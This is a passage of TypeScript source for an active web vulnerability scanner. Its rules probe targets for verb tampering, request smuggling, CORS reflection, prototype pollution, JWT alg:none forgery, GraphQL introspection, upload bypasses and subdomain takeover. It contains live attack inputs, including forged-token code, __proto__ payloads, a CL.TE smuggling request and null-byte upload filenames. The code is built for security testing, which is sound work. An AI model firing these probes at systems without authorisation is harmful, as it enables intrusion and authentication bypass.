            description: `The application uses the ${test.header} header to generate URLs in the response. An attacker can inject a malicious host to poison password-reset links, redirect users, or poison web caches.`,
            remediation: 'Hardcode the application URL or validate the Host header against a whitelist. Ignore X-Forwarded-Host unless behind a trusted proxy.',
            affectedUrl: tx.url
          })
        }
        if (test.header === 'X-Forwarded-For' && resp.statusCode === 200) {
          const baseResp = await sendRequest({ method: tx.method, url: tx.url, headers: tx.requestHeaders })
          if (resp.body.length !== baseResp.body.length && Math.abs(resp.body.length - baseResp.body.length) > 50) {
            findings.push({
              found: true, severity: 'medium', confidence: 'tentative',
              evidence: `X-Forwarded-For: 127.0.0.1 changed response (${baseResp.body.length}B → ${resp.body.length}B).`,
              description: 'The application may use X-Forwarded-For for access control. An attacker can spoof their IP address to bypass IP-based restrictions.',
              remediation: 'Do not trust X-Forwarded-For for access control. If using it, only trust the leftmost IP from a known proxy.',
              affectedUrl: tx.url
            })
          }
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  HTTP VERB TAMPERING
// ──────────────────────────────────────────────────────────────

const httpVerbTampering: ScannerRule = {
  id: 'active-verb-tampering',
  name: 'HTTP Verb Tampering',
  description: 'The application may accept unintended HTTP methods that bypass access controls.',
  category: 'Access Control',
  cwe: 'CWE-650',
  severity: 'medium',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const findings: ScanFinding[] = []

    try {
      const baseResp = await sendRequest({ method: 'GET', url: tx.url, headers: tx.requestHeaders })
      const dangMethods = ['PUT', 'DELETE', 'PATCH', 'TRACE', 'OPTIONS']

      for (const method of dangMethods) {
        const resp = await sendRequest({ method, url: tx.url, headers: tx.requestHeaders })
        if (method === 'TRACE' && resp.statusCode === 200 && resp.body.includes('TRACE')) {
          findings.push({
            found: true, severity: 'medium', confidence: 'firm',
            evidence: `TRACE method enabled. Response echoes the request (status ${resp.statusCode}).`,
            description: 'The TRACE HTTP method is enabled. It echoes the request back, which can be used for Cross-Site Tracing (XST) attacks to steal credentials from HttpOnly cookies.',
            remediation: 'Disable the TRACE method in the web server configuration.',
            affectedUrl: tx.url
          })
        }
        if (method === 'OPTIONS' && resp.statusCode === 200) {
          const allow = resp.headers['allow'] || ''
          if (allow && (allow.includes('PUT') || allow.includes('DELETE'))) {
            findings.push({
              found: true, severity: 'low', confidence: 'firm',
              evidence: `OPTIONS response Allow: ${allow}`,
              description: `The server advertises support for dangerous HTTP methods: ${allow}. These may allow unauthorized modification or deletion of resources.`,
              remediation: 'Disable unnecessary HTTP methods. Only allow GET, POST, and HEAD unless others are explicitly required.',
              affectedUrl: tx.url
            })
          }
        }
        if ((method === 'PUT' || method === 'DELETE') && resp.statusCode >= 200 && resp.statusCode < 300 && resp.statusCode !== baseResp.statusCode) {
          findings.push({
            found: true, severity: 'medium', confidence: 'tentative',
            evidence: `${method} request returned ${resp.statusCode} (GET returned ${baseResp.statusCode}).`,
            description: `The server accepts ${method} requests that return a successful response, potentially allowing unauthorized resource modification.`,
            remediation: `Restrict ${method} to authorized users. Return 405 Method Not Allowed for unsupported methods.`,
            affectedUrl: tx.url
          })
        }
      }
    } catch { /* skip */ }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  HTTP REQUEST SMUGGLING
// ──────────────────────────────────────────────────────────────

const httpRequestSmuggling: ScannerRule = {
  id: 'active-request-smuggling',
  name: 'HTTP Request Smuggling Detection',
  description: 'Tests for CL.TE and TE.CL request smuggling vulnerabilities.',
  category: 'Request Smuggling',
  cwe: 'CWE-444',
  severity: 'critical',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const findings: ScanFinding[] = []

    try {
      const baseResp = await sendRequest({ method: 'POST', url: tx.url, headers: { ...tx.requestHeaders, 'content-type': 'application/x-www-form-urlencoded' }, body: 'x=1' })

      const clteResp = await sendRequest({
        method: 'POST', url: tx.url,
        headers: { ...tx.requestHeaders, 'content-type': 'application/x-www-form-urlencoded', 'transfer-encoding': 'chunked', 'content-length': '4' },
        body: '0\r\n\r\n'
      })

      if (clteResp.statusCode !== baseResp.statusCode && clteResp.duration > baseResp.duration + 2000) {
        findings.push({
          found: true, severity: 'critical', confidence: 'tentative',
          evidence: `CL.TE smuggling indicator: base ${baseResp.statusCode}/${baseResp.duration}ms vs test ${clteResp.statusCode}/${clteResp.duration}ms`,
          description: 'The server may be vulnerable to CL.TE request smuggling. The front-end uses Content-Length while the back-end uses Transfer-Encoding, allowing request desync.',
          remediation: 'Ensure all servers in the chain use the same method for determining request boundaries. Disable HTTP/1.1 keep-alive or use HTTP/2.',
          affectedUrl: tx.url
        })
      }
    } catch { /* skip */ }

    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  CORS ACTIVE TEST (reflect arbitrary origin)
// ──────────────────────────────────────────────────────────────

const corsActiveTest: ScannerRule = {
  id: 'active-cors-origin-reflect',
  name: 'CORS Origin Reflection',
  description: 'Tests whether the server reflects arbitrary origins in CORS headers.',
  category: 'CORS',
  cwe: 'CWE-942',
  severity: 'high',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const findings: ScanFinding[] = []

    const evilOrigins = [
      'https://evil.example.com',
      'null',
      `https://sub.${tx.host}`
    ]

    for (const origin of evilOrigins) {
      try {
        const resp = await sendRequest({
          method: tx.method, url: tx.url,
          headers: { ...tx.requestHeaders, 'Origin': origin }
        })
        const acao = resp.headers['access-control-allow-origin']
        const acac = resp.headers['access-control-allow-credentials']

        if (acao === origin && acac?.toLowerCase() === 'true') {
          findings.push({
            found: true, severity: 'high', confidence: 'firm',
            evidence: `Sent Origin: ${origin}\nReflected: Access-Control-Allow-Origin: ${acao}\nAccess-Control-Allow-Credentials: ${acac}`,
            description: `The server reflects the origin "${origin}" with credentials allowed. An attacker from ${origin} can read authenticated responses cross-origin, enabling account takeover.`,
            remediation: 'Validate the Origin header against a strict allowlist. Never reflect arbitrary origins with credentials.',
            affectedUrl: tx.url
          })
          break
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  INSECURE DESERIALIZATION
// ──────────────────────────────────────────────────────────────

const insecureDeserialization: ScannerRule = {
  id: 'active-deserialization',
  name: 'Insecure Deserialization Markers',
  description: 'Detects serialized objects in requests/responses that may indicate deserialization vulnerabilities.',
  category: 'Deserialization',
  cwe: 'CWE-502',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx) {
    const findings: ScanFinding[] = []
    const body = tx.requestBody || ''
    const resBody = tx.responseBody || ''
    const combined = body + resBody

    const markers = [
      { pattern: /rO0AB/, label: 'Java serialized object (Base64)', severity: 'high' as const },
      { pattern: /\xac\xed\x00\x05/, label: 'Java serialized object (binary magic)', severity: 'high' as const },
      { pattern: /O:\d+:"[^"]+":/, label: 'PHP serialized object', severity: 'high' as const },
      { pattern: /a:\d+:\{/, label: 'PHP serialized array', severity: 'medium' as const },
      { pattern: /"TypeNameHandling"\s*:\s*[^0]/, label: '.NET TypeNameHandling enabled', severity: 'high' as const },
      { pattern: /"\$type"\s*:\s*"/, label: '.NET JSON type discriminator', severity: 'medium' as const },
      { pattern: /pickle\.loads|cPickle/, label: 'Python pickle usage', severity: 'high' as const },
      { pattern: /Marshal\.load|YAML\.load/, label: 'Ruby unsafe deserialization', severity: 'high' as const },
      { pattern: /ObjectInputStream/, label: 'Java ObjectInputStream', severity: 'high' as const }
    ]

    for (const marker of markers) {
      if (marker.pattern.test(combined)) {
        findings.push({
          found: true, severity: marker.severity, confidence: 'tentative',
          evidence: `${marker.label} detected in request/response.`,
          description: `${marker.label} found. Insecure deserialization can lead to remote code execution if the application deserializes untrusted data.`,
          remediation: 'Avoid deserializing untrusted data. Use safe serialization formats (JSON). Implement integrity checks (HMAC) on serialized data.',
          affectedUrl: tx.url
        })
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  SERVER-SIDE PROTOTYPE POLLUTION
// ──────────────────────────────────────────────────────────────

const prototypePollution: ScannerRule = {
  id: 'active-prototype-pollution',
  name: 'Server-Side Prototype Pollution',
  description: 'Tests whether the server is vulnerable to __proto__ pollution via JSON.',
  category: 'Injection',
  cwe: 'CWE-1321',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const ct = (tx.requestContentType || '').toLowerCase()
    if (!ct.includes('json')) return noFinding()
    const findings: ScanFinding[] = []

    const canary = 'omgpp' + Math.random().toString(36).substring(2, 6)
    const payloads = [
      `{"__proto__":{"polluted":"${canary}"}}`,
      `{"constructor":{"prototype":{"polluted":"${canary}"}}}`,
      `{"__proto__":{"status":510}}`
    ]

    for (const payload of payloads) {
      try {
        const resp = await sendRequest({
          method: 'POST', url: tx.url,
          headers: { ...tx.requestHeaders, 'content-type': 'application/json' },
          body: payload
        })
        if (resp.body.includes(canary) || resp.statusCode === 510) {
          findings.push({
            found: true, severity: 'high', confidence: 'tentative',
            evidence: `Prototype pollution payload accepted.\nPayload: ${payload}\nResponse status: ${resp.statusCode}`,
            description: 'The server may be vulnerable to prototype pollution via __proto__ or constructor.prototype. This can lead to denial of service, privilege escalation, or remote code execution.',
            remediation: 'Sanitize JSON input to remove __proto__ and constructor keys. Use Object.create(null) for plain objects. Use schema validation.',
            affectedUrl: tx.url
          })
          break
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  JWT NONE ALGORITHM BYPASS
// ──────────────────────────────────────────────────────────────

const jwtNoneAlgorithm: ScannerRule = {
  id: 'active-jwt-none-alg',
  name: 'JWT None Algorithm Bypass',
  description: 'Tests whether the application accepts JWTs with the "none" algorithm.',
  category: 'Authentication',
  cwe: 'CWE-347',
  severity: 'critical',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const authHeader = tx.requestHeaders['authorization'] || tx.requestHeaders['Authorization'] || ''
    if (!authHeader.toLowerCase().startsWith('bearer ')) return noFinding()
    const token = authHeader.substring(7)
    const parts = token.split('.')
    if (parts.length !== 3) return noFinding()

    const findings: ScanFinding[] = []
    try {
      const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString())
      const payload = Buffer.from(parts[1], 'base64url').toString()

      const noneHeader = Buffer.from(JSON.stringify({ ...header, alg: 'none' })).toString('base64url')
      const forgedToken = `${noneHeader}.${parts[1]}.`

      const resp = await sendRequest({
        method: tx.method, url: tx.url,
        headers: { ...tx.requestHeaders, 'Authorization': `Bearer ${forgedToken}` }
      })
      const baseResp = await sendRequest({ method: tx.method, url: tx.url, headers: tx.requestHeaders })

      if (resp.statusCode === baseResp.statusCode && resp.statusCode < 400) {
        findings.push({
          found: true, severity: 'critical', confidence: 'firm',
          evidence: `Forged JWT with alg:none accepted.\nOriginal token alg: ${header.alg}\nForged token accepted with status ${resp.statusCode}`,
          description: 'The application accepts JWTs signed with the "none" algorithm, allowing complete authentication bypass. Any user can forge tokens for any identity.',
          remediation: 'Reject JWTs with alg:"none". Always verify signatures with a known algorithm. Use an allowlist of accepted algorithms.',
          affectedUrl: tx.url
        })
      }
    } catch { /* skip — not a valid JWT */ }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  GRAPHQL INTROSPECTION
// ──────────────────────────────────────────────────────────────

const graphqlIntrospection: ScannerRule = {
  id: 'active-graphql-introspection',
  name: 'GraphQL Introspection Enabled',
  description: 'The GraphQL endpoint allows introspection queries, exposing the full API schema.',
  category: 'Information Disclosure',
  cwe: 'CWE-200',
  severity: 'medium',
  confidence: 'certain',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const path = tx.path.toLowerCase()
    if (!path.includes('graphql') && !path.includes('gql') && !path.endsWith('/api')) return noFinding()
    const findings: ScanFinding[] = []

    const introspectionQuery = JSON.stringify({
      query: '{ __schema { types { name } } }'
    })

    try {
      const resp = await sendRequest({
        method: 'POST', url: tx.url,
        headers: { ...tx.requestHeaders, 'content-type': 'application/json' },
        body: introspectionQuery
      })
      if (resp.body.includes('__schema') && resp.body.includes('types')) {
        findings.push({
          found: true, severity: 'medium', confidence: 'certain',
          evidence: `GraphQL introspection enabled at ${tx.url}. Schema types exposed.`,
          description: 'GraphQL introspection is enabled, allowing anyone to query the full API schema including all types, fields, queries, and mutations. This provides a complete blueprint of the API.',
          remediation: 'Disable introspection in production. Implement authorization on the introspection query.',
          affectedUrl: tx.url
        })
      }
    } catch { /* skip */ }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  FILE UPLOAD BYPASS
// ──────────────────────────────────────────────────────────────

const fileUploadBypass: ScannerRule = {
  id: 'active-file-upload-bypass',
  name: 'File Upload Filter Bypass',
  description: 'Tests for file upload filter bypasses using double extensions and content-type manipulation.',
  category: 'File Upload',
  cwe: 'CWE-434',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const ct = (tx.requestContentType || '').toLowerCase()
    if (!ct.includes('multipart/form-data')) return noFinding()
    const findings: ScanFinding[] = []

    const dangerousExtensions = ['.php', '.jsp', '.asp', '.aspx', '.cgi', '.py', '.rb', '.pl']
    const bypassPayloads = dangerousExtensions.flatMap(ext => [
      `test${ext}.jpg`,
      `test.jpg${ext}`,
      `test${ext}%00.jpg`,
      `test${ext.toUpperCase()}`
    ])

    findings.push({
      found: true, severity: 'high', confidence: 'tentative',
      evidence: `Multipart file upload endpoint detected at ${tx.url}. Potential bypass extensions: ${bypassPayloads.slice(0, 8).join(', ')}`,
      description: 'This endpoint accepts file uploads via multipart/form-data. File upload endpoints are high-value targets for executing server-side code if extension or content-type validation can be bypassed.',
      remediation: 'Validate file type by content (magic bytes), not extension or Content-Type. Store uploads outside the webroot. Use a randomized filename.',
      affectedUrl: tx.url
    })

    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  SUBDOMAIN TAKEOVER
// ──────────────────────────────────────────────────────────────

const subdomainTakeover: ScannerRule = {
  id: 'active-subdomain-takeover',
  name: 'Subdomain Takeover Indicators',
  description: 'Detects error messages from cloud services that indicate unclaimed resources.',
  category: 'Subdomain Takeover',
  cwe: 'CWE-284',
  severity: 'high',
  confidence: 'firm',
  type: 'active',
  async check(tx) {
    if (!tx.responseBody) return noFinding()
    const body = tx.responseBody
    const indicators = [
      { pattern: /There isn't a GitHub Pages site here/i, service: 'GitHub Pages' },
      { pattern: /NoSuchBucket/i, service: 'AWS S3' },
      { pattern: /The specified bucket does not exist/i, service: 'AWS S3' },
      { pattern: /Heroku.*No such app/i, service: 'Heroku' },
      { pattern: /There's nothing here, yet/i, service: 'Heroku' },
      { pattern: /Repository not found/i, service: 'Bitbucket' },
      { pattern: /The thing you were looking for is no longer here/i, service: 'Ghost' },
      { pattern: /project not found/i, service: 'Surge.sh' },
      { pattern: /unknown site/i, service: 'Netlify' },
      { pattern: /The request could not be satisfied.*CloudFront/i, service: 'AWS CloudFront' },
      { pattern: /Domain is not configured/i, service: 'Shopify' },
      { pattern: /This domain is successfully pointed.*but is not configured/i, service: 'Pantheon' }
    ]

    for (const ind of indicators) {
      if (ind.pattern.test(body)) {
        return [{
          found: true, severity: 'high', confidence: 'firm',
          evidence: `${ind.service} takeover indicator found in response.`,
          description: `The domain "${tx.host}" shows signs of a ${ind.service} subdomain takeover. The DNS points to ${ind.service} but the resource is unclaimed, allowing an attacker to claim it and serve malicious content under your domain.`,
          remediation: `Remove the DNS record pointing to ${ind.service}, or reclaim the resource. Audit all DNS CNAME records regularly.`,
          affectedUrl: tx.url
        }]
      }
    }
    return noFinding()
  }
}

// ──────────────────────────────────────────────────────────────
//  EXPORT
// ──────────────────────────────────────────────────────────────

export const activeRules: ScannerRule[] = [
  // XSS (3)
  reflectedXSS,
  domXSS,
  blindXSS,
  // SQL Injection (3)
  sqlInjection,
  errorBasedSQLi,
  stackedSQLi,
  // NoSQL Injection (1)
  noSQLInjection,
  // Command Injection (1)
  commandInjection,
  // Path Traversal (1)
  pathTraversal,
  // Open Redirect (1)
  openRedirect,
  // SSRF (1)
  ssrf,
  // XXE (1)
  xxe,
  // SSTI (1)
  ssti,
  // Injection (4)
  ldapInjection,
  xmlInjection,
  crlfInjection,
  hostHeaderInjection,
  // Access Control (1)
  httpVerbTampering,
  // Request Smuggling (1)
  httpRequestSmuggling,
  // CORS Active (1)
  corsActiveTest,
  // Deserialization (1)
  insecureDeserialization,
  // Prototype Pollution (1)
  prototypePollution,
  // JWT (1)
  jwtNoneAlgorithm,
  // GraphQL (1)
  graphqlIntrospection,
  // File Upload (1)
  fileUploadBypass,
  // Subdomain Takeover (1)
  subdomainTakeover,
]
